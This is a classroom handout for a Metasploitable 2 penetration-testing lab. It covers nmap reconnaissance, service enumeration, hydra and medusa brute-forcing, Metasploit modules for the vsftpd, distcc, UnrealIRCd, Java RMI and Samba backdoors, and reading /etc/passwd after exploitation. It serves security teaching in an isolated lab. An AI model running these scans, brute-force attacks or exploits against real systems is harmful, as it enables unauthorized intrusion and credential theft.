# Class 26

## Introduction to Metasploitable 2

Metasploitable 2 is an intentionally vulnerable Ubuntu Linux VM built for practicing
penetration testing in a **legal, isolated lab environment**. Never run these
commands against systems you don't own or don't have written permission to test.

Setup assumption: Kali Linux (attacker) and Metasploitable2 (target) are both VMs
on the same **host-only / internal** virtual network, so they can't reach the
internet or your real LAN. Throughout, replace `<TARGET>` with Metasploitable2's
IP (find it by logging into Metasploitable2 with `msfadmin`/`msfadmin` and running
`ifconfig`).

Default Metasploitable2 credentials: `msfadmin` / `msfadmin` (also `user`/`user`,
`service`/`service`, `root` has no password set by default on some images).

---

## 1. Discovery & Reconnaissance

These commands find and fingerprint the target before touching any service.

1. `ifconfig` (on Metasploitable2) — find the target's own IP address.
2. `ping -c 4 <TARGET>` — confirm the target is alive and reachable.
3. `arp -a` — view the local ARP cache / discover hosts already talked to.
4. `netdiscover -r 192.168.56.0/24` — ARP-scan the subnet to find live hosts.
5. `nmap -sn 192.168.56.0/24` — host-discovery-only scan (ping scan) of the subnet.
6. `nmap -sS <TARGET>` — stealthy TCP SYN scan of the top 1000 ports.
7. `nmap -p- <TARGET>` — scan **all** 65535 TCP ports.
8. `nmap -sU --top-ports 20 <TARGET>` — scan common UDP ports.
9. `nmap -sV <TARGET>` — service/version detection on open ports.
10. `nmap -O <TARGET>` — OS fingerprinting (needs sudo for raw sockets).
11. `nmap -A <TARGET>` — aggressive scan: OS detect + version detect + scripts + traceroute.
12. `nmap -sC -sV -p- <TARGET> -oN nmap_full.txt` — full script+version scan saved to a file (what most real engagements start with).
13. `nmap --script vuln <TARGET>` — run nmap's vulnerability-detection script category.

---

## 2. Enumerating Specific Services

Metasploitable2 deliberately runs old, misconfigured daemons. Go port by port.

### FTP (port 21 — vsftpd 2.3.4, has a backdoor)
14. `nmap -p21 -sV --script ftp-anon <TARGET>` — check for anonymous FTP login.
15. `ftp <TARGET>` then login as `anonymous`/blank — confirm anonymous access.

### SSH (port 22)
16. `nmap -p22 -sV --script ssh2-enum-algos <TARGET>` — enumerate supported SSH algorithms.
17. `ssh msfadmin@<TARGET>` — log in with default creds to confirm weak credentials.

### Telnet (port 23)
18. `nmap -p23 -sV <TARGET>` — confirm telnet banner (cleartext protocol — a teaching point about sniffing).
19. `telnet <TARGET> 23` — attempt a login to show credentials travel in plaintext.

### SMTP (port 25)
20. `nmap -p25 -sV --script smtp-commands <TARGET>` — list supported SMTP commands.
21. `nc -nv <TARGET> 25` then type `VRFY root` — user enumeration via VRFY.

### DNS (port 53)
22. `nmap -p53 -sV <TARGET>` — check if a DNS/bind service is exposed.
23. `dig @<TARGET> version.bind chaos txt` — attempt to leak BIND version info.

### HTTP (port 80) & misc web apps (DVWA, Mutillidae, TWiki, phpMyAdmin)
24. `nmap -p80 -sV --script http-enum <TARGET>` — discover common web directories/apps.
25. `curl -I http://<TARGET>/` — grab HTTP headers/server banner.
26. `curl http://<TARGET>/phpinfo.php` — pull PHP configuration disclosure page.
27. `whatweb http://<TARGET>` — fingerprint the web technology stack.
28. `nikto -h http://<TARGET>` — automated web vulnerability scan.
29. `dirb http://<TARGET>/ /usr/share/wordlists/dirb/common.txt` — brute-force hidden directories.
30. `gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt` — faster alternative directory brute-forcer.

### RPC / NFS / Samba (ports 111, 139, 445, 2049)
31. `rpcinfo -p <TARGET>` — list registered RPC services (NFS, mountd, etc.).
32. `showmount -e <TARGET>` — list NFS exports (often world-writable `/`!).
33. `nmap -p139,445 -sV --script smb-os-discovery <TARGET>` — fingerprint Samba/OS over SMB.
34. `enum4linux -a <TARGET>` — full SMB enumeration: users, shares, policies.
35. `smbclient -L //<TARGET>/ -N` — list SMB shares with a null session.

### MySQL (port 3306) & PostgreSQL (port 5432)
36. `nmap -p3306 -sV --script mysql-info <TARGET>` — fingerprint MySQL version/config.
37. `mysql -h <TARGET> -u root` — attempt root login with no password (common on Metasploitable2).
38. `nmap -p5432 -sV --script pgsql-brute <TARGET>` — brute-force PostgreSQL credentials via script.

### VNC / X11 (ports 5900, 6000)
39. `nmap -p5900 -sV --script vnc-info <TARGET>` — check VNC authentication type (often "none").

### Java RMI / distccd / Ingreslock (ports 1099, 3632, 1524)
40. `nmap -p1099,3632,1524 -sV <TARGET>` — these three ports map directly to well-known Metasploit exploits (Java RMI registry, distcc, ingreslock backdoor shell).

### IRC backdoor (UnrealIRCd, port 6667)
41. `nmap -p6667 -sV --script irc-botnet-channels <TARGET>` — detect the backdoored UnrealIRCd service.

---

## 3. Credential Attacks

42. `hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://<TARGET>` — brute-force SSH login.
43. `hydra -L userlist.txt -P passlist.txt ftp://<TARGET>` — brute-force FTP login with user+pass lists.
44. `medusa -h <TARGET> -u root -P /usr/share/wordlists/rockyou.txt -M mysql` — alternative brute-forcer, here against MySQL.

---

## 4. Exploitation with Metasploit Framework

45. `msfconsole` — launch the Metasploit console.
46. `search vsftpd` — find the vsftpd 2.3.4 backdoor module.
    ```
    use exploit/unix/ftp/vsftpd_234_backdoor
    set RHOSTS <TARGET>
    run
    ```
47. `search distcc` — find and run the distccd remote code execution exploit.
    ```
    use exploit/unix/misc/distcc_exec
    set RHOSTS <TARGET>
    run
    ```
48. UnrealIRCd backdoor exploit:
    ```
    use exploit/unix/irc/unreal_ircd_3281_backdoor
    set RHOSTS <TARGET>
    run
    ```
49. Java RMI server exploit:
    ```
    use exploit/multi/misc/java_rmi_server
    set RHOSTS <TARGET>
    run
    ```
50. Samba "username map script" command injection (CVE-2007-2447):
    ```
    use exploit/multi/samba/usermap_script
    set RHOSTS <TARGET>
    run
    ```
51. Once you have a session: `sessions -l` then `sessions -i <id>` to interact with it.
52. Inside a Meterpreter/shell session: `sysinfo`, `getuid`, `whoami`, `cat /etc/passwd` — basic post-exploitation checks.

---

## 5. Suggested Teaching Flow (demo order)

1. Scan (nmap) → show open ports.
2. Enumerate each interesting port (FTP, SMB, HTTP, MySQL) → show what's leaking.
3. Pick the easiest win first: **vsftpd 2.3.4 backdoor** (command #46) — instant root shell, great "wow" moment.
4. Show **Samba usermap_script** (command #50) and **distcc** (#47) as second examples.
5. Wrap up with post-exploitation basics (#51–52) and a discussion of why each
   vulnerability exists (old software, default creds, misconfig) and how it's
   fixed in real environments (patching, disabling anonymous access, strong
   passwords, network segmentation).

## Notes on tooling
Most of these tools (`nmap`, `enum4linux`, `nikto`, `dirb`/`gobuster`, `hydra`,
`medusa`, `whatweb`, `msfconsole`) come preinstalled on Kali Linux / Parrot OS.
If teaching from a plain Ubuntu attacker box, install with:
```
sudo apt update && sudo apt install -y nmap enum4linux nikto dirb gobuster hydra medusa whatweb metasploit-framework smbclient
```
